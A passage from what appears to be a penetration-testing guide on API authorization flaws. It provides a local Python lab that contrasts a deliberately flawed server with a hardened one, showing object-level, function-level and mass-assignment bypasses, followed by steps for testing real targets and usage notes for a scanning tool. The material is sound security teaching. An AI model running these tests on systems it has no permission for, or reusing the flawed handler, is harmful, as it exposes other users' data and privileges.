> flaw already proven on test accounts.

### Step 1 — Run the lab

Save as `api_lab.py` and run `python3 api_lab.py`. Standard
library only; each build starts on an ephemeral loopback port.
Note the discipline the script models: one variable per replay
(only the credential changes), the response body decides (the
marker string, not the status code alone), and mass assignment is
verified by reading the role back as admin, never from the PATCH
response.

```python
#!/usr/bin/env python3
"""BOLA / BFLA / mass-assignment lab on 127.0.0.1, stdlib only.

Accounts A and B are paired standard users in tenant 1, C is in
tenant 2, D is admin. Order 1001 belongs to A and carries the marker
the peer sweep looks for. The flawed build authenticates but does not
authorize per object, per function, or per property; the hardened
build enforces the role matrix on every route.
"""
import http.client
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

TOKENS = {"lab-token-a": ("a", "user", 1), "lab-token-b": ("b", "user", 1),
          "lab-token-c": ("c", "user", 2), "lab-token-d": ("d", "admin", 1)}


def fresh_state():
    return {"orders": {1001: {"id": 1001, "owner": "a", "tenant": 1,
                              "title": "lab-order-alpha"},
                       2001: {"id": 2001, "owner": "b", "tenant": 1,
                              "title": "lab-order-beta"}},
            "users": {"b": {"id": "b", "role": "user", "tenant": 1}}}


def make_handler(hardened, state):
    class Handler(BaseHTTPRequestHandler):
        def log_message(self, *args):
            pass

        def _caller(self):
            auth = self.headers.get("Authorization", "")
            return TOKENS.get(auth.removeprefix("Bearer "))

        def _send(self, code, obj):
            data = json.dumps(obj).encode()
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def do_GET(self):
            caller = self._caller()
            if caller is None:
                return self._send(401, {"error": "unauthenticated"})
            user, role, tenant = caller
            if self.path.startswith("/api/v1/orders/"):
                order = state["orders"].get(int(self.path.rsplit("/", 1)[1]))
                if order is None:
                    return self._send(404, {"error": "not found"})
                if hardened and role != "admin" and (
                        order["owner"] != user or order["tenant"] != tenant):
                    return self._send(404, {"error": "not found"})
                return self._send(200, order)
            if self.path == "/api/v1/admin/users":
                if hardened and role != "admin":
                    return self._send(403, {"error": "forbidden"})
                return self._send(200, list(state["users"].values()))
            self._send(404, {"error": "not found"})

        def do_PATCH(self):
            caller = self._caller()
            if caller is None:
                return self._send(401, {"error": "unauthenticated"})
            user, role, _ = caller
            length = int(self.headers.get("Content-Length", 0))
            body = json.loads(self.rfile.read(length) or b"{}")
            if self.path == "/api/v1/users/b":
                if hardened:
                    body = {k: v for k, v in body.items()
                            if k in ("display_name",)}
                state["users"]["b"].update(body)
                return self._send(200, state["users"]["b"])
            self._send(404, {"error": "not found"})

    return Handler


def call(port, method, path, token=None, body=None):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    conn.request(method, path,
                 body=json.dumps(body) if body is not None else None,
                 headers=headers)
    resp = conn.getresponse()
    result = resp.status, json.loads(resp.read() or b"{}")
    conn.close()
    return result


def run(hardened):
    state = fresh_state()
    server = ThreadingHTTPServer(("127.0.0.1", 0),
                                  make_handler(hardened, state))
    threading.Thread(target=server.serve_forever, daemon=True).start()
    port = server.server_address[1]
    try:
        results = {
            "owner reads own 1001": call(port, "GET", "/api/v1/orders/1001",
                                         "lab-token-a"),
            "peer B reads A 1001 (BOLA)": call(
                port, "GET", "/api/v1/orders/1001", "lab-token-b"),
            "tenant C reads 1001": call(port, "GET", "/api/v1/orders/1001",
                                        "lab-token-c"),
            "anon reads 1001": call(port, "GET", "/api/v1/orders/1001"),
            "B calls admin list (BFLA)": call(
                port, "GET", "/api/v1/admin/users", "lab-token-b"),
            "B sets own role (mass-assign)": call(
                port, "PATCH", "/api/v1/users/b", "lab-token-b",
                {"role": "admin"}),
        }
        # Verify persistence as admin, never from the PATCH response.
        _, users = call(port, "GET", "/api/v1/admin/users", "lab-token-d")
        results["B role as admin sees it"] = (200, users[0]["role"])
        return results
    finally:
        server.shutdown()


def main():
    for hardened in (False, True):
        label = "hardened" if hardened else "flawed  "
        for name, (status, body) in run(hardened).items():
            print(f"{label} {name}: {status} {body}")
    flawed, hardened = run(False), run(True)
    assert flawed["peer B reads A 1001 (BOLA)"][1]["title"] == "lab-order-alpha"
    assert flawed["B role as admin sees it"][1] == "admin"
    assert hardened["owner reads own 1001"][0] == 200
    assert hardened["peer B reads A 1001 (BOLA)"][0] == 404
    assert hardened["tenant C reads 1001"][0] == 404
    assert hardened["anon reads 1001"][0] == 401
    assert hardened["B calls admin list (BFLA)"][0] == 403
    assert hardened["B role as admin sees it"][1] == "user"
    print("PROVEN: BOLA, BFLA and mass assignment only on the flawed build")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

### Step 2 — Read the matrix

Expected output, exactly:

```text
flawed   owner reads own 1001: 200 {'id': 1001, 'owner': 'a', 'tenant': 1, 'title': 'lab-order-alpha'}
flawed   peer B reads A 1001 (BOLA): 200 {'id': 1001, 'owner': 'a', 'tenant': 1, 'title': 'lab-order-alpha'}
flawed   tenant C reads 1001: 200 {'id': 1001, 'owner': 'a', 'tenant': 1, 'title': 'lab-order-alpha'}
flawed   anon reads 1001: 401 {'error': 'unauthenticated'}
flawed   B calls admin list (BFLA): 200 [{'id': 'b', 'role': 'user', 'tenant': 1}]
flawed   B sets own role (mass-assign): 200 {'id': 'b', 'role': 'admin', 'tenant': 1}
flawed   B role as admin sees it: 200 admin
hardened owner reads own 1001: 200 {'id': 1001, 'owner': 'a', 'tenant': 1, 'title': 'lab-order-alpha'}
hardened peer B reads A 1001 (BOLA): 404 {'error': 'not found'}
hardened tenant C reads 1001: 404 {'error': 'not found'}
hardened anon reads 1001: 401 {'error': 'unauthenticated'}
hardened B calls admin list (BFLA): 403 {'error': 'forbidden'}
hardened B sets own role (mass-assign): 200 {'id': 'b', 'role': 'user', 'tenant': 1}
hardened B role as admin sees it: 200 user
PROVEN: BOLA, BFLA and mass assignment only on the flawed build
```

| Cell | Flawed | Hardened | Reading |
|---|---|---|---|
| Owner A reads own order | 200 + marker | 200 + marker | Control: the route and object are real |
| Peer B reads A's order | 200 + marker | 404 | BOLA (API1:2023); consistent 404 hides existence |
| Tenant C reads tenant-1 order | 200 + marker | 404 | Tenant crossing on the same route |
| Anonymous reads order | 401 | 401 | Authentication holds in both; authorization is the gap |
| B calls admin user list | 200 | 403 | BFLA (API5:2023) |
| B PATCHes own `role` | Persisted as `admin` | Ignored, stays `user` | Mass assignment (API3:2023), verified as admin |

### Step 3 — Carry it to a real target

Build the expected role matrix before testing, create paired test
objects under A and B, then replay each function as owner, peer,
cross-tenant, higher role, and anonymous — across path, query,
body, and header ID carriers, and across read, write, delete,
batch, and export variants. A 200 without the owner's marker is
not a finding; a marker in a peer response is, whatever the status
code argues. Report the completed matrix with the findings, clean
up test accounts and objects, and retest after the fix with the
same script shape: every flawed cell must flip to its hardened
value while the owner control stays 200.

## Self-check

Before closing authentication and authorization testing, confirm:

- [ ] Scope, accounts, and permission recorded before any active step.
- [ ] Account plan covers owner, peer, cross-tenant, higher role, anonymous.
- [ ] Test objects created under each test account and inventoried.
- [ ] Authentication baselines captured for every credential type.
- [ ] No, empty, malformed, and expired credential cases all tested.
- [ ] Token claims, lifetime, audience, and scope verified per token type.
- [ ] Logout, reset, and role change revocation behaviour recorded.
- [ ] Role matrix built from sourced expectations before testing.
- [ ] BOLA tested for every ID location: path, query, body, header.
- [ ] BOLA covered reads, writes, deletes, batch, and export variants.
- [ ] BFLA tested using the higher role's own captured traffic.
- [ ] Role-field and mass-assignment escalation paths checked on test accounts.
- [ ] Tenant crossing tested on reads, lists, search, exports, and files.
- [ ] GraphQL field, mutation, and global-ID authorization checked.
- [ ] Every positive re-run once and confirmed with fresh captures.
- [ ] No real user data accessed, stored, or included in evidence.
- [ ] Completed role matrix attached with no blank cells.
- [ ] Findings written as Evidence -> Finding -> Path.
- [ ] Test accounts, tokens, and objects cleaned up or handed back.
- [ ] Untested roles, functions, and surfaces listed honestly.

## Sources & references

- OWASP API Security Project — *API Security Top 10 (2023)*:
  API1 Broken Object Level Authorization through API10 Unsafe
  Consumption of APIs; category names, ordering, and risk framing
  for the mapped methodology in this skill.
  https://api-security.owasp.org/editions/2023/en/0x11-t10/
  https://owasp.org/projects/api-security-project
- OWASP Cheat Sheet Series — *REST Security Cheat Sheet*:
  authentication, authorization, transport, and error-handling
  controls referenced in the defence notes. cheatsheetseries.owasp.org
- OWASP Cheat Sheet Series — *GraphQL Cheat Sheet* and
  *Authorization Cheat Sheet*: resolver-level authorization and
  deny-by-default policy guidance.
  https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html
- IETF RFC 6749 — *The OAuth 2.0 Authorization Framework*: grant
  types, authorization-code handling, redirect URI matching, and
  token endpoint behaviour tested in the OAuth deep dive.
- IETF RFC 6750 — *OAuth 2.0 Bearer Token Usage*: bearer token
  transport, the Authorization header form, and why tokens in URLs
  are discouraged.
- IETF RFC 7636 — *Proof Key for Code Exchange (PKCE)*: code
  challenge and verifier mechanics tested in the code-flow cases.
- IETF RFC 8725 — *JSON Web Token Best Current Practices*: JWT
  validation, algorithm, and typ/aud/iss handling at the API layer.
  https://www.rfc-editor.org/rfc/rfc8725.html
- IETF RFC 9700 — *Best Current Practice for OAuth 2.0 Security*:
  code-reuse revocation, refresh-token rotation, and sender
  constraining guidance.
  https://www.rfc-editor.org/info/rfc9700
- Amazon Web Services — *Signature Version 4 signing process*
  documentation: canonical request, signed headers, and credential
  scope that the HMAC verification tests are modelled on.
- jwt_tool documentation (ticarpi/jwt_tool): test modes (-M at),
  tamper mode (-T), and exploit modes (-X a, -X k, -X s) used in
  the tooling workflow.
- kiterunner documentation (assetnote/kiterunner): scan and kb
  replay commands, kite wordlist format, and rate controls.
- Arjun documentation (s0md3v/Arjun): hidden parameter discovery
  flags for query, JSON, and form parameter sets.
- mitmproxy documentation: addon API (HTTPFlow, ctx.log) used by
  the identity-swap addon, and httpx request API for the replay.
- Autorize and AuthMatrix (Burp Suite extensions): per-role replay
  and role-matrix testing concepts described in the tooling
  workflow; see the PortSwigger BApp Store listings.
- Postman and Newman documentation: collection test scripts
  (pm.test, pm.response) and the Newman CLI reporters used to run
  the role matrix headlessly.
- Kong Gateway and Apigee documentation: plugin and policy
  ordering, route scoping, and preflight handling referenced in
  the gateway misconfiguration tests.
- AWS API Gateway documentation: Lambda and JWT authorizers,
  authorizer result caching, stage deployments, and resource
  policies referenced in the AWS bypass patterns.

---
*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

api-authn-authz - BOLA and BFLA matrix with two real sessions.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/api_authz.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py api-authz --help
```

Sinopsis: `usage: api_authz [-h] --url URL [--token TOKEN] [--token2 TOKEN2] [--header HEADER] [--method METHOD] [--data DATA] [--ids IDS] [--admin [ADMIN ...]] [--trust-headers] [--min-len MIN_LEN] [--timeout TIMEOUT] [--evidence EVIDENCE]`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py api-authz --url 'https://target.tld'
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py api-authz --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--url URL` | https://api/orders/{id} |
| `--token TOKEN` | token akun A |
| `--token2 TOKEN2` | token akun B |
| `--header HEADER` | — |
| `--method METHOD` | — |
| `--data DATA` | — |
| `--ids IDS` | 1,2,3 atau uuid list |
| `--trust-headers` | — |
| `--min-len MIN_LEN` | — |
| `--timeout TIMEOUT` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
